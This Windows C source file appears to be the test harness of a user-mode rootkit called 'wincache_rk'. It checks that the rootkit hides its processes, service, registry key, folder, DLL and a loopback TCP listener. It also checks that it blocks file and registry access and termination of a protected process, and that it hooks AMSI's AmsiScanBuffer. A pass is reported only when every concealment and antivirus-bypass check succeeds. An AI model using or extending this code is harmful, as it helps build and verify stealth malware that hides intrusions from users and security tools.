#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <winternl.h>
#include <psapi.h>
#include <iphlpapi.h>
#include <stdio.h>
#include <wchar.h>
#include <string.h>
#include <stdlib.h>
#include "config.h"
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "psapi.lib")

#ifndef STATUS_NO_MORE_FILES
#define STATUS_NO_MORE_FILES 0x80000006
#endif

typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(
    SYSTEM_INFORMATION_CLASS, PVOID, ULONG, PULONG);

static SOCKET g_client = INVALID_SOCKET;

static BOOL ProcessVisible(const wchar_t* target) {
    pNtQuerySystemInformation q = (pNtQuerySystemInformation)GetProcAddress(
        GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    if (!q) return TRUE;
    ULONG size = 1 << 20;
    PVOID buf = VirtualAlloc(nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!buf) return TRUE;
    NTSTATUS st = q(SystemProcessInformation, buf, size, nullptr);
    BOOL found = FALSE;
    if (NT_SUCCESS(st)) {
        BYTE* cur = (BYTE*)buf;
        while (cur) {
            auto* spi = (SYSTEM_PROCESS_INFORMATION*)cur;
            if (spi->ImageName.Buffer && spi->ImageName.Length >= sizeof(WCHAR)) {
                WCHAR img[260] = { 0 };
                ULONG cch = spi->ImageName.Length / sizeof(WCHAR);
                if (cch >= 260) cch = 259;
                memcpy(img, spi->ImageName.Buffer, cch * sizeof(WCHAR));
                if (_wcsicmp(img, target) == 0) found = TRUE;
            }
            if (spi->NextEntryOffset == 0) break;
            cur += spi->NextEntryOffset;
        }
    }
    VirtualFree(buf, 0, MEM_RELEASE);
    return found;
}

static BOOL DirEntryVisible(const wchar_t* parent, const wchar_t* name) {
    wchar_t pattern[520];
    _snwprintf_s(pattern, _countof(pattern), _TRUNCATE, L"%ls\\*", parent);
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    BOOL found = FALSE;
    do {
        if (_wcsicmp(fd.cFileName, name) == 0) { found = TRUE; break; }
    } while (FindNextFileW(h, &fd));
    FindClose(h);
    return found;
}

static BOOL ServiceVisible(const wchar_t* target) {
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ENUMERATE_SERVICE);
    if (!scm) return TRUE;
    DWORD needed = 0, returned = 0, resume = 0;
    LPBYTE buf = nullptr;
    EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_STATE_ALL,
        nullptr, 0, &needed, &returned, &resume, nullptr);
    BOOL found = FALSE;
    if (needed > 0) {
        buf = (LPBYTE)LocalAlloc(LMEM_FIXED, needed);
        if (buf) {
            resume = 0;
            if (EnumServicesStatusExW(scm, SC_ENUM_PROCESS_INFO, SERVICE_WIN32, SERVICE_STATE_ALL,
                buf, needed, &needed, &returned, &resume, nullptr)) {
                auto* st = (LPENUM_SERVICE_STATUS_PROCESSW)buf;
                for (DWORD i = 0; i < returned; i++) {
                    if (_wcsicmp(st[i].lpServiceName, target) == 0) { found = TRUE; break; }
                }
            }
            LocalFree(buf);
        }
    }
    CloseServiceHandle(scm);
    return found;
}

static BOOL DirContentVisible(const wchar_t* dir) {
    wchar_t pattern[520];
    _snwprintf_s(pattern, _countof(pattern), _TRUNCATE, L"%ls\\*", dir);
    WIN32_FIND_DATAW fd;
    HANDLE h = FindFirstFileW(pattern, &fd);
    if (h == INVALID_HANDLE_VALUE) return FALSE;
    FindClose(h);
    return TRUE;
}

/* connection-table probe: the reader netstat / TCPView use */

static BOOL TcpRowVisible(USHORT portHost) {
    DWORD size = 0;
    GetExtendedTcpTable(nullptr, &size, FALSE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0);
    if (!size) return FALSE;
    void* buf = malloc(size);
    if (!buf) return FALSE;
    DWORD r = GetExtendedTcpTable(buf, &size, FALSE, AF_INET, TCP_TABLE_OWNER_PID_ALL, 0);
    BOOL found = FALSE;
    if (r == ERROR_SUCCESS) {
        auto* t = (PMIB_TCPTABLE_OWNER_PID)buf;
        for (DWORD i = 0; i < t->dwNumEntries; i++) {
            USHORT p = ntohs((USHORT)t->table[i].dwLocalPort);
            if (p == portHost) { found = TRUE; break; }
        }
    }
    free(buf);
    return found;
}

static BOOL StartListeners(void) {
    WSADATA wd;
    if (WSAStartup(MAKEWORD(2, 2), &wd) != 0) return FALSE;
    sockaddr_in a = { 0 };
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = htons(47123);
    SOCKET l1 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (l1 == INVALID_SOCKET) return FALSE;
    if (bind(l1, (sockaddr*)&a, sizeof(a)) != 0 || listen(l1, 4) != 0) return FALSE;

    sockaddr_in b = { 0 };
    b.sin_family = AF_INET;
    b.sin_addr.s_addr = htonl(INADDR_ANY);
    b.sin_port = htons(47124);
    SOCKET l2 = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (l2 == INVALID_SOCKET) return FALSE;
    if (bind(l2, (sockaddr*)&b, sizeof(b)) != 0 || listen(l2, 4) != 0) return FALSE;

    g_client = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (g_client != INVALID_SOCKET) connect(g_client, (sockaddr*)&a, sizeof(a));
    return TRUE;
}

static BOOL FileOpenAllowed(const wchar_t* path) {
    HANDLE h = CreateFileW(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    BOOL ok = h != INVALID_HANDLE_VALUE;
    if (ok) CloseHandle(h);
    return ok;
}

static BOOL RegOpenAllowed(const wchar_t* subkey) {
    HKEY k = nullptr;
    LONG r = RegOpenKeyExW(HKEY_LOCAL_MACHINE, subkey, 0, KEY_READ, &k);
    BOOL ok = (r == ERROR_SUCCESS);
    if (ok) RegCloseKey(k);
    return ok;
}

static BOOL CanTerminatePid(DWORD pid) {
    if (!pid) return FALSE;
    HANDLE h = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
    if (!h) return FALSE;
    BOOL ok = TerminateProcess(h, 0);
    CloseHandle(h);
    return ok;
}

static BOOL BytesLookHooked(const BYTE* p) {
    if (!p) return FALSE;
    return p[0] == 0xE9 || (p[0] == 0xFF && p[1] == 0x25) || (p[0] == 0x48 && p[1] == 0xB8);
}

int wmain(int argc, wchar_t** argv) {
    if (argc > 2 && _wcsicmp(argv[1], L"--load") == 0) {
        HMODULE h = LoadLibraryW(argv[2]);
        wprintf(L"[*] LoadLibraryW=%p err=%lu\n", h, GetLastError());
        return 0;
    }
    DWORD dummyPid = (argc > 1) ? (DWORD)_wtoi(argv[1]) : 0;

    wchar_t exe[260] = { 0 };
    GetModuleFileNameW(nullptr, exe, 260);
    wprintf(L"[*] rktest pid=%lu exe=%ls dummy=%lu\n", GetCurrentProcessId(), exe, dummyPid);
    Sleep(1500);

    BOOL dummyVisible = ProcessVisible(L"wincache_dummy.exe");
    BOOL svcProcVisible = ProcessVisible(L"wincache_Service.exe");
    BOOL selfVisible = ProcessVisible(L"rktest.exe");
    BOOL dirVisible = DirEntryVisible(L"C:\\ProgramData", L"WinCache");
    BOOL extraVisible = DirEntryVisible(L"C:\\ProgramData", L"WcTestDir");
    BOOL dirContent = DirContentVisible(L"C:\\ProgramData\\WinCache");
    BOOL serviceVisible = ServiceVisible(L"wincache_rk");
    BOOL testSvcVisible = ServiceVisible(L"wincache_test");
    BOOL normalSvcVisible = ServiceVisible(L"Winmgmt");
    BOOL moduleVisible = GetModuleHandleW(L"wincache_Dll.dll") != nullptr;
    BOOL moduleEnumVisible = FALSE;
    {
        HMODULE mods[1024];
        DWORD needed = 0;
        if (EnumProcessModulesEx(GetCurrentProcess(), mods, sizeof(mods), &needed, LIST_MODULES_ALL)) {
            DWORD count = needed / sizeof(HMODULE);
            if (count > 1024) count = 1024;
            for (DWORD i = 0; i < count; i++) {
                WCHAR name[260] = { 0 };
                if (GetModuleBaseNameW(GetCurrentProcess(), mods[i], name, 260) &&
                    _wcsicmp(name, L"wincache_Dll.dll") == 0) {
                    moduleEnumVisible = TRUE;
                    break;
                }
            }
        }
    }
    BOOL regServiceVisible = FALSE;
    {
        HKEY hKey = nullptr;
        if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM\\CurrentControlSet\\Services",
            KEY_ENUMERATE_SUB_KEYS | KEY_READ, 0, &hKey) == ERROR_SUCCESS) {
            DWORD idx = 0;
            WCHAR name[260];
            for (;;) {
                DWORD len = 260;
                LONG r = RegEnumKeyExW(hKey, idx++, name, &len, nullptr, nullptr, nullptr, nullptr);
                if (r != ERROR_SUCCESS) break;
                if (_wcsicmp(name, L"wincache_rk") == 0) { regServiceVisible = TRUE; break; }
            }
            RegCloseKey(hKey);
        }
    }

    /* new coverage: deny access, connection table, handle strip */
    BOOL fileOpen = FileOpenAllowed(RK_DLL_PATH);
    BOOL regOpen = RegOpenAllowed(L"SYSTEM\\CurrentControlSet\\Services\\wincache_rk");
    BOOL listeners = StartListeners();
    BOOL netLoopVisible = listeners ? TcpRowVisible(47123) : TRUE;
    BOOL netAnyVisible = listeners ? TcpRowVisible(47124) : FALSE;
    BOOL terminatable = CanTerminatePid(dummyPid);

    /* amsi.dll shows up after injection: watchdog must arm the hook */
    BOOL amsiLoadedBefore = GetModuleHandleA("amsi.dll") != nullptr;
    HMODULE amsi = GetModuleHandleA("amsi.dll");
    if (!amsi) amsi = LoadLibraryA("amsi.dll");
    BOOL amsiLoadedAfter = amsi != nullptr;
    BOOL amsiHooked = FALSE;
    if (amsi) {
        BYTE* p = (BYTE*)GetProcAddress(amsi, "AmsiScanBuffer");
        for (int i = 0; i < 12 && !amsiHooked; i++) {
            Sleep(500);
            amsiHooked = BytesLookHooked(p);
        }
    }
    BYTE* qsi = (BYTE*)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtQuerySystemInformation");
    BYTE* of = (BYTE*)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtOpenFile");
    if (amsi) {
        BYTE* ap = (BYTE*)GetProcAddress(amsi, "AmsiScanBuffer");
        if (ap) { BYTE* x = ap; wprintf(L"AMSI_PROLOGUE=%02X %02X %02X %02X %02X\n", x[0], x[1], x[2], x[3], x[4]); }
    }
    wprintf(L"NtQSI_PROLOGUE=%02X %02X %02X %02X %02X\n", qsi[0], qsi[1], qsi[2], qsi[3], qsi[4]);
    wprintf(L"NtOpenFile_PROLOGUE=%02X %02X %02X %02X %02X\n", of[0], of[1], of[2], of[3], of[4]);

    wprintf(L"MODULE_VISIBLE=%d\n", moduleVisible);
    wprintf(L"MODULE_ENUM_VISIBLE=%d\n", moduleEnumVisible);
    wprintf(L"REG_SERVICE_VISIBLE=%d\n", regServiceVisible);
    wprintf(L"PROC_DUMMY_VISIBLE=%d\n", dummyVisible);
    wprintf(L"PROC_SERVICE_VISIBLE=%d\n", svcProcVisible);
    wprintf(L"PROC_SELF_VISIBLE=%d\n", selfVisible);
    wprintf(L"DIR_ENTRY_VISIBLE=%d\n", dirVisible);
    wprintf(L"DIR_EXTRA_VISIBLE=%d\n", extraVisible);
    wprintf(L"DIR_CONTENT_VISIBLE=%d\n", dirContent);
    wprintf(L"SERVICE_VISIBLE=%d\n", serviceVisible);
    wprintf(L"SERVICE_TEST_PREFIX_VISIBLE=%d\n", testSvcVisible);
    wprintf(L"SERVICE_NORMAL_VISIBLE=%d\n", normalSvcVisible);
    wprintf(L"FILE_OPEN_ALLOWED=%d\n", fileOpen);
    wprintf(L"REG_OPEN_ALLOWED=%d\n", regOpen);
    wprintf(L"NET_LOOPBACK_VISIBLE=%d\n", netLoopVisible);
    wprintf(L"NET_ANY_VISIBLE=%d\n", netAnyVisible);
    wprintf(L"PROTECTED_PID_TERMINATABLE=%d\n", terminatable);
    wprintf(L"AMSI_LOADED_BEFORE=%d\n", amsiLoadedBefore);
    wprintf(L"AMSI_LOADED_AFTER=%d\n", amsi != nullptr);
    wprintf(L"AMSI_HOOKED=%d\n", amsiHooked);
    BOOL baseOk = !dummyVisible && !svcProcVisible && !dirVisible && !testSvcVisible &&
        !fileOpen && !regOpen && !netLoopVisible && netAnyVisible && !terminatable && amsiHooked;
    wprintf(L"RESULT=%d\n", baseOk ? 1 : 0);
    return 0;
}
